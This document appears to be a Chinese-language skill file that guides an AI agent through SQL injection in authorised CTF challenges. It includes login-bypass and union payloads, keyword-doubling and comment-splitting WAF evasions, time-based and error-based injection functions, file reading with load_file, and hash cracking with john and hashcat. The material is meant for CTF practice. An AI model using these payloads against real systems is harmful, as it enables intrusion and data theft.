---
name: sql-injection
description: 授权 CTF 中查询、登录、筛选参数出现数据库相关差异时，验证 SQL 注入并依据证据选择后续实验。
---

# SQL 注入实验

## 0. 先确定"成功的判据"（oracle）

- 先记录失败页与成功页分别长什么样：状态码、长度、正文摘要、响应头、`Set-Cookie`、重定向、耗时。
- **如果所有失败请求的正文摘要完全相同，说明只有 1 bit 反馈（成功/失败）。** 此时不要做二分、不要微调 payload，
  必须构造"一次必然为真"的完整 payload；微调只会得到一串相同的摘要。
- **"必然为真的 payload"也失败时，先怀疑自己假设的查询形状错了，而不是"没有注入"。** 按 §2 逐条排除。
- 错误被抑制（`error_reporting(0)`、`@`、统一失败页）时，语法错误不会体现为差异，不能拿"没有报错"当"没有注入"。

## 1. 过滤器已知时先求解，不要手写

- 拿到 `$blacklist` / `str_ireplace` / `preg_replace` 之类的源码时，先用 `bypass_lab` 把"期望后端看到的 SQL"
  反解成"能过过滤的 payload"，再按原方法、原编码发送。
- 替换为空的单趟替换 ⇒ 双写可复原：`oorr`→`or`、`ununionion`→`union`、`seselectlect`→`select`、`flflagag`→`flag`。
- **过滤器是全局删词，标识符也会中招**：`password`→`passwd`、`information`→`infmation`、`order`→`der`。
  需要写这些列名/表名时同样要双写（`passwoorrd`、`infmation` 需自行推导可用写法），或改用 `0x` 十六进制字符串绕开。
- 拿不准时把候选 payload 代入 `bypass_lab` 验证"过滤后到底变成什么"，不要凭记忆断言。

### 1.1 WAF 是正则/子串拦截时，双写无效，改用注释拆分

- **先分辨 WAF 类型**：单独发一个含 `union` 的 payload，如果返回一个**独立的拦截页**（长度/状态码与失败页都不同），
  说明是"匹配即拦"，不是"替换为空"。
- 替换为空 ⇒ 双写（`ununionion`）可复原；**匹配即拦 ⇒ 双写无效**，`ununionion` 仍含 `union`。
- 匹配即拦时的绕过（MySQL）：
  - 内联注释拆关键字：`uni/**/on sel/**/ect 1,2,3`（`/**/` 当空格用）；
  - 字符串/路径用 `0x` hex，避免含被拦词；
  - 报错函数被拦就换别的报错函数（见 §2.3.1）。
- 先发一个**只含单个关键字**的最小 payload 确认黑名单粒度，再逐项绕过，一次只改一个维度。

## 1.5 入口发现：静态首页 ≠ 真实端点

- 首页正文对任何输入都返回**完全相同的状态码/长度/摘要** ⇒ 这是静态介绍页，不是注入点；
  对 `?id=` / `username=` 反复盲注只会得到一串相同的摘要（空转）。
- 先 `run_command`/`curl` 抓首页完整 HTML，读 `<form action="...">` 与字段名，注意 method 是 GET 还是 POST。
- 把真实请求打到 **form action 指向的端点**（常见 `check.php` / `login.php` / `admin.php` / `do.php`）。
- form action 缺省时逐个探测常见登录端点，并在真实端点上做**阳性对照**（明显错误 vs 明显正确）。
- 不要在静态首页上验证注入判据。

## 2. 登录 / 单行查询：假设清单（一次验证一个完整假设）

上一行失败不代表"没有注入"，往往只是命中了下一个假设。按命中率从上往下走，每步只改一个维度：

| # | 假设 | 参考 payload | 判据 |
|---|---|---|---|
| 1 | 单引号上下文，口令校验在 SQL 里 | `admin' or 1=1#` | 登录成功/出现 flag/长度变化 |
| 2 | 双引号上下文 | `admin"#`、`admin" or 1=1#` | 同上 |
| 3 | 反斜杠转义（`addslashes`/`mysql_real_escape_string`） | `admin\` 与 `admin\` + 后续条件 | `admin\` 与普通失败页不同，或 `\'` 被吃掉 |
| 4 | **口令校验在 PHP 侧**（`$row['password']==md5($p)`） | `1' union select 1,'admin','<md5>'#`，同时 `password=<明文>` | 只要行取到且哈希对得上就登录成功；这是"or 1=1 无效"时最可能的原因 |
| 5 | 列数未知 | `1' union select 1#`、`1' union select 1,2#` … 逐个加 | 报错/回显列数；无回显时按 3 列（id, username, password）优先试 |
| 6 | 数字型参数 | `1 or 1=1#`、`1 and 1=2#` | 真假差异 |
| 7 | 只回显部分结果 | `1' union select 1,(select ...),3#` | 关注正文里出现的新字段 |
| 8 | 完全无回显，只有登录成败 | 布尔盲注 `admin' and substr((select ...),1,1)='a'#` | 每次只判断一个字符，先确认判据稳定 |

- `or 1=1` 无效但 `union select` 也拿不到行时，考虑 `username` 与 `password` 是**两条独立查询**，或登录后又做了一次 `SELECT`。
- 表单是 `multipart/form-data` 时，`application/x-www-form-urlencoded` 通常也能被 PHP 解析；
  但两种都试一次（有题目会检查 `Content-Type`），差别只在编码，不要当成"注入点不存在"。
- 遇到"成功才显示 flag"的题，真实判据只有 1 bit：把 payload 设计成"成功即必然出现 flag"，不要设计成"差异对比"。

### 2.1 时间盲注：最省事的 oracle

- `username=admin' and sleep(3)#`（`and`/`sleep` 通常不在黑名单；注意 `or`/`where` 这类词本身仍要双写）。
- **3 秒内没有延迟（<0.3s）基本可以判定：这个参数没有进入 SQL**（被转义、预处理，或根本没用到）。
  此时不要继续换引号，应该换**注入点**：`"` 上下文、`\` 转义、`submit` 字段、
  `User-Agent` / `X-Forwarded-For` / `Referer` 等请求头。
- 时间判据重复 2–3 次取中位数，并与正常请求耗时对照，排除网络抖动。

### 2.2 若 sleep 也没有延迟

| 现象 | 可能原因 | 下一步（各 1 步） |
|---|---|---|
| `admin' and sleep(3)#` 无延迟 | 单引号被转义 / 用了预处理 | 试 `admin\`（吃掉闭合引号）、试 `"` 上下文 |
| 两种引号都无延迟 | 注入点不在这个字段 | 试 `submit`、Cookie、`X-Forwarded-For`、`User-Agent` |
| 头部也无延迟 | 注入点在别处（其他路由/参数） | 回到入口枚举：只保留 `Location`/`Set-Cookie` 的响应头做判据 |

### 2.3 拿到回显之后：先把数据取完

一旦某条 union 能回显数据，本轮的唯一目标就是**把 flag 取出来**，不要再回头验证"注入是否存在"。

- **先分清三种响应**（同一入口应当能区分）：
  | 现象 | 含义 |
  |---|---|
  | 500 / 显式报错 | SQL 或 PHP 错误（列数不对、语法错、被过滤成空串） |
  | 与失败页同长同摘要 | 查询返回 0 行（表为空 / 条件不匹配），**不是**"源码泄露分支" |
  | 长度/摘要变化且出现新字段 | 回显成功，继续导出 |
- **空表就换表**：`flag` 表为空是常见障眼法，真正的数据往往在 `users`（题目叫"Hack admin password"时尤其如此）。
- 导出顺序：`table_name` → `column_name` → 具体数据；每步只改一个字段。
- 回显列要确认顺序：先 `union select 1,2,3#` 看哪几列被打印，再把要读的字段放进去。
- 标识符同样会被过滤器改：`information_schema` → `infoorrmation_schema`、`password` → `passwoorrd`，
  写列名时用 `bypass_lab` 求解，别直接抄。
- 聚合时用 `0x3a`（冒号）拼接，避免再引入引号：`group_concat(username,0x3a,passwoorrd)`。
- **注释符要按传输方式写**：用 `curl --data-urlencode` / `http_request` 的 urlencoded body 时写 `%23`；
  用浏览器表单（`enctype=multipart/form-data`）时写**字面量 `#`**——在浏览器里输入 `%23` 会被原样发送，
  SQL 收到的是 `users%23`，直接语法错误（500）。不确定时用 `-- -`（两者都安全）。
- **能回显时优先读源码/文件**：`union select 1,load_file('/var/www/html/index.php'),3#` 往往一步就能看到
  真实的登录判定与 flag 位置；失败再试 `/var/www/html/flag.php`、`/flag`、`/flag.txt`。
  返回 NULL 时先查权限：`select 1,@@secure_file_priv,3#`、`select 1,current_user(),3#`。
- **500 是可靠的错误信号**：同一入口 `500` = SQL/PHP 报错、基线长度 = 0 行、变长且出现字段 = 回显成功。
  这三者可以当 oracle 用（例如 `if(条件,1,extractvalue(1,1))` 制造可控报错）。

### 2.3.1 报错注入：extractvalue/updatexml 被拦时的回退

- 报错注入依赖**错误信息回显到页面**：`and extractvalue(1,concat(0x7e,(select ...)))` /
  `and updatexml(1,concat(0x7e,(select ...)),1)`。
- **常见报错函数被 WAF 拦时，双写无效，直接换函数**（保持注入点/闭合符/要导出的表达式不变）：
  - `floor(rand(0)*2) group by` 重复键报错；
  - `exp(~(select ...))` 数值溢出；
  - `GTID_SUBSET(concat(0x7e,(select ...)),1)`；
  - `geometrycollection(...)`、`ST_LatFromGeoHash(...)`、`updatexml` 本身换参。
- 报错正文为空（错误被 `@`/统一失败页抑制）⇒ 退到布尔/时间盲注。

### 2.4 登录判定模型：先判断"取到行"和"登录成功"是不是同一个分支

- **回显 ≠ 登录成功**。如果页面只是把查询到的行打印出来（例如 `admin<br><hash><br>`），却没有 flag，
  说明"取到行"和"判定通过"是两个分支，别把回显当成成功。
- 用一条不带注入的请求区分：`username=admin&password=<库里的哈希>`。
  - 若它能取出 admin 行却没有 flag → SQL 是字符串比较，**登录判定在 PHP 侧**做 `md5($_POST['password']) == $row['password']`；
    题目叫"Hack admin password"时，这就是在要求你**还原明文**，而不是绕过。
  - 若连行都取不到 → 判定在 SQL 侧，直接构造恒真条件。
- 需要还原明文时，优先级：小字典 → `john --format=raw-md5 --wordlist=...` →
  `hashcat -m 0 -a 3`（纯数字/小写短串）→ 都没有就换思路（别的表/别的分支）。
  容器里自带 `/usr/share/john/password.lst`（若已安装）与 hashcat 的 mask 文件。
- PHP 的 `===` 类型陷阱：`union select 1,...` 返回的是 int，若代码写成 `$row['id']==='1'` 就会失配；
  伪造行时把 id 写成字符串 `'1'` 再试一次。
- 若判定同时用 `$_POST['username']` 和行内 `username`，两者必须一致；否则无论怎么伪造都会失败——
  这时应当去还原真实口令，而不是继续改 union。

## 3. 通用纪律

- 用 `http_request` 保存正常请求基线，包括方法、编码、参数、Cookie、重定向和正文。优先确认参数确实参与查询。
- 每次只改变一个参数；成对条件对照并重复基线。错误页面只能说明异常，不能单独证明 SQL 注入。
- 区分动态正文、失效会话、参数校验、缓存和数据库行为；正文摘要不同不等于真假条件成立。
- 根据报错或源代码判断数据库与查询上下文；没有证据时标注未知，不混用不同数据库的语法。
- 已确认可显示查询结果时，先验证输出位置与结构；只有真假差异时，先验证稳定判据再做有限读取。
- 可使用 `sqlmap_check` 验证，但先检查参数模型，保持原方法、会话和参数。**有 WAF 时 sqlmap 的否定结论不可信**：
  它的 payload 会被过滤器抹掉，测的是"被改写后的请求"。要检测就用 tamper 或手工构造。
- 只读取完成题目所需的最少数据；不执行写库、删除、持久化或系统命令。发现 flag 后核验实际响应并结束。
- 三次无新证据时检查请求是否被正确编码、Cookie 是否有效、参数是否被使用，然后切换假设。不要机械追加引号或扩大扫描范围。

## 4. 本技能自带分析器（`detectors.py`）

同目录的 `detectors.py` 会从历史里自动找"**产生了非基线响应的 union 请求**"，
把 union 关键字前最近的引号作为**可用闭合符**，直接写进提示词的"已知事实"：

```
[注入上下文] 可用闭合符：双引号 "（step 47 的 union 响应为非基线 good/200/313）；
             单引号的 payload 都回到基线，换上下文之前不要再用它闭合。
```

- 基线 = 出现次数最多的响应指纹（通常是失败页）；
- 只有"响应 ≠ 基线"的 union 请求才算数，所以不会把失败的 payload 误判成可用上下文；
- 这段推断属于本技能，不写进 `utils/facts.py`（事实板只负责收集客观数据并渲染结论）；
- 模型不需要自己归纳引号，看到这一行就照它执行。
